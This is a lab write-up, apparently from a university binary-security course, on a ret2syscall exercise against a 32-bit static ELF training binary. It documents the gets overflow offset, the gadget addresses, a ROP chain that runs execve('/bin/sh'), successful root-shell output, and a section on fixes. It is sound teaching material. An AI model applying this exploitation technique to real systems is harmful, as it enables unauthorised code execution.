# 实验 03 ret2syscall 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 样本 | [experiments/03_ret2syscall/ret2syscall](../experiments/03_ret2syscall/ret2syscall) |
| SHA-256 | `d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe` |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39，GNU readelf 2.42，pwntools 4.15.1，ROPgadget |
| 利用脚本 | [experiments/03_ret2syscall/exp3.py](../experiments/03_ret2syscall/exp3.py) |
| 非交互验证 | [experiments/03_ret2syscall/verify.py](../experiments/03_ret2syscall/verify.py) |
| 原始证据 | [elf](../evidence/03_ret2syscall_elf.txt)、[偏移与 gadget](../evidence/03_ret2syscall_offset.txt)、[成功结果](../evidence/03_ret2syscall_shell.txt) |

## 结论

- 样本是 32 位 i386 **静态链接** ELF：`No PIE`、`Partial RELRO`、`No canary`、`NX enabled`（`GNU_STACK` 为 `RW`）。
- 与 ret2shellcode 不同，这次栈不可执行，`checksec` 只有一行 `NX: NX enabled`；二进制里没有 `system` 函数，但 `.rodata` 里有 `"/bin/sh"` 字符串（`0x080BE408`）。
- 利用方式按课件第 31–38 页：不跳 libc，而是用 ROP 把寄存器配齐后直接触发 `execve` 系统调用：`eax=0xb`、`ebx=addr("/bin/sh")`、`ecx=0`、`edx=0`、`int 0x80`。
- 三个 gadget 都在静态链接进来的 glibc 代码里（`pop eax ; ret`、`pop edx ; pop ecx ; pop ebx ; ret`、`int 0x80`），地址固定（No PIE）。
- `gets` 覆盖偏移仍是 112 字节（`0x70`）。payload 140 字节，发送后 `int 0x80` 直接得到 `/bin/sh`，三次验证均输出 `uid=0(root)`。

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF32`、小端、`Intel 80386`、**statically linked**、带调试信息且未剥离 | 静态链接的 32 位 x86 样本，glibc 全部代码都嵌在可执行文件里 |
| 装载段 | `LOAD 0x08048000 R E 0xa07d9`、`LOAD 0x080e9f44 RW 0x23c0` | 代码段可执行；数据段只读不执行 |
| 栈 | `GNU_STACK … RW`，无 `E` 标志 | 栈不可执行，shellcode 路线失效 |
| NX | checksec `NX: NX enabled`（无 `Stack: Executable` 行） | 与 ret2shellcode 的关键差异 |
| PIE | `Type: EXEC`，`No PIE (0x8048000)` | 代码与 rodata 地址固定，可直接填 gadget 地址 |
| RELRO | 有 `GNU_RELRO`，无 `BIND_NOW` | Partial RELRO（静态链接下影响有限） |
| Canary | `No canary found`，无 `__stack_chk_fail` 符号 | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space` 为 `2` | 不影响：No PIE 时代码/rodata 地址固定 |
| 输入 | `main` 直接调用 `_IO_gets` | 无界读入是漏洞来源 |

## 输入路径与覆盖偏移

`main`（完整反汇编见 elf 证据）：

```text
08048e77: mov    DWORD PTR [esp],0x80be410
08048e7e: call   _IO_puts            ; "This time, no system() and NO SHELLCODE!!!"
08048e83: mov    DWORD PTR [esp],0x80be43b
08048e8a: call   _IO_puts            ; "What do you plan to do?"
08048e8f: lea    eax,[esp+0x1c]      ; buf
08048e93: mov    [esp],eax
08048e96: call   _IO_gets            ; 无界读入
08048e9b: mov    eax,0x0
08048ea0: leave
08048ea1: ret
```

在 `call _IO_gets` 前（`0x08048e96`）下断点，gdb 实测 `buf=0xffffd29c`、`ebp=0xffffd308`，`ebp+4-buf = 0x70 = 112`。栈帧布局与 ret2shellcode 相同：

```text
低地址                                                              高地址
buf: [ 'A' × 112 ][ ret ]
     buf+0        buf+112
```

`"/bin/sh"` 字符串：`strings -tx` 显示文件偏移 `76408`（十六进制 `0x76408`）。它在第一个 `LOAD` 段内（`0x0 → 0x08048000`），对应虚拟地址 `0x08048000 + 0x76408 = 0x080BE408`，属于 `.rodata`。gdb `x/s 0x080be408` 输出 `"/bin/sh"` 确认；紧邻的 `0x080BE410` 正是 `main` 里 `puts` 的第一个字符串。

## ROP 链设计

系统调用（int 0x80）的传参寄存器：`eax` 为调用号，`ebx/ecx/edx` 为前三个参数。

```text
execve("/bin/sh", NULL, NULL):
  eax = 0xb          ; SYS_execve
  ebx = 0x080BE408   ; 路径
  ecx = 0            ; argv
  edx = 0            ; envp
```

ROPgadget 搜索与 `objdump` 反汇编确认的 gadget：

| gadget | 地址 | 反汇编 |
| --- | --- | --- |
| `pop eax ; ret` | `0x080bb196` | `58 c3`（`_Unwind_GetDataRelBase+0x6`） |
| `pop edx ; pop ecx ; pop ebx ; ret` | `0x0806eb90` | `5a 59 5b c3`（`__lll_unlock_wake_private+0x20`） |
| `int 0x80` | `0x08049421` | `cd 80`（`__libc_setup_tls+0x141`） |

课件第 36 页的链是 `pop eax; ret`、`pop ecx; pop ebx; ret`、`pop edx; ret` 三个独立 gadget；本样本没有单独的 `pop edx ; ret`，但 `0x0806eb90` 恰好是 `pop edx ; pop ecx ; pop ebx ; ret`，一次弹出三个寄存器，链更短：

```text
低地址                                                              高地址
buf: [ 'A' × 112 ][ pop eax ; ret ][ 0xb ]
                  [ pop edx ; pop ecx ; pop ebx ; ret ][ 0 ][ 0 ][ 0x080BE408 ]
                  [ int 0x80 ]
```

`main` 的 `leave; ret` 弹出返回地址后进入链首：`pop eax; ret` 把 `0xb` 弹进 `eax` 并 ret 到下一个 gadget；`pop edx; pop ecx; pop ebx; ret` 依次弹出 `edx=0`、`ecx=0`、`ebx=0x080BE408`；最后 `int 0x80` 触发 `execve`，进程变成 `/bin/sh`。

payload 大小：`112 + 4×7 = 140` 字节。`gets` 可读任意长度，无需担心截断。

## 验证结果

`verify.py` 在 ASLR=2 时连续三次运行均成功（完整输出见 shell 证据）：

```text
[*] payload = 140 bytes
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
/mnt/e/projects/BinarySecurityLab/experiments/03_ret2syscall
[verify] result = OK
```

`x86_64` 是 WSL2 宿主内核的架构，样本本身是 32 位 i386，不影响利用。

## 防护与修复

- 根因仍是 `gets` 无边界检查，应改用 `fgets` 并处理超长输入、读取失败与换行。
- 本例 NX 已经把栈和堆置为不可执行，shellcode 路线失效，这正是课件引入 ROP 的原因——但 ROP 只是绕过手段，不能替代输入边界修复。
- 修复方向上：Canary 可在返回地址被改写前检测溢出；PIE 让代码和 rodata 地址随机化（gadget 与 `/bin/sh` 地址不再固定）；Full RELRO 收紧 GOT。对静态链接样本，最有效的仍是消除无界读入。
- 系统调用入口 `int 0x80` 与可写代码页（如 JIT）都属于攻击面，安全加固中可考虑 seccomp 白名单限制可用的系统调用。

## 截图与演示证据

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` 整段 | ret2syscall 静态链接与保护机制（NX enabled、No PIE、No canary） |
| 图 2 | `readelf -lW` 的 `LOAD`/`GNU_STACK` 行、`.rodata` 节 | 代码段 R E、栈 RW、`/bin/sh` 所在节 |
| 图 3 | gdb 断点处 `offset = 0x70` 与 `x/s 0x080be408` | 覆盖偏移与 `/bin/sh` 地址 |
| 图 4 | ROPgadget 的 `pop eax; ret`、`pop edx; pop ecx; pop ebx; ret`、`int 0x80` | 三个 gadget 的地址 |
| 图 5 | `verify.py` 输出 `uid=0(root)` | ROP → int 0x80 利用成功 |

## 参考

- 课件第 31–38 页：ret2syscall 的系统调用原理、寄存器传参、ROPgadget 搜索与覆盖示意。
- 基础 ROP 教程（课件第 4 页）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>。
- 系统调用号 `0xb = SYS_execve`（i386）：<https://github.com/torvalds/linux/blob/master/arch/x86/entry/syscalls/syscall_32.tbl>。
